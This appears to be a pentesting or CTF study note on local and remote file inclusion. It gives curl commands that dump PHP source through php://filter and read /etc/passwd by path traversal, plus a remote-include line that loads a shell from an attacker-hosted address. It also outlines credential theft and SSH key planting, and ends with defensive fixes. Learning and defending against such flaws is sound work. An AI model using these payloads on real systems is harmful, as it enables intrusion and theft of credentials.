# File Inclusion (LFI / RFI)

A parameter that controls which file the app loads, abused to read files, dump source, or
run code. ~6 boxes. Reference:
[PayloadsAllTheThings — LFI](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion).

## Dump source first

An LFI isn't automatically RCE — read the source first to find the execution primitive:

```bash
curl "http://$TARGET/index.php?file=php://filter/convert.base64-encode/resource=upload.php" | base64 -d
curl "http://$TARGET/index.php?file=../../../../etc/passwd"      # confirm + find users
```

## Turn it into access

- **Secrets** — read config/DB files for plaintext creds, then auth elsewhere.
- **`zip://` execution** — point the include at an uploaded ZIP + internal filename when the
  upload dir blocks `.php` (pairs with [file upload](file-upload-bypass.md)).
- **RFI** — if remote includes are on, include an attacker-hosted payload directly:
  `?file=http://$KALI/shell.txt`.
- **Key planting** — LFI + a writable path to drop an SSH key for a user.

## Root cause & fix

User input flowing into an include/file path, often with dangerous wrappers and
`allow_url_include` on.

**Fix (blue team):** map requests to a server-side allow-list of IDs, not paths;
canonicalise + confine to a base dir; `allow_url_include=Off`; `open_basedir`; keep secrets
out of web-reachable files.
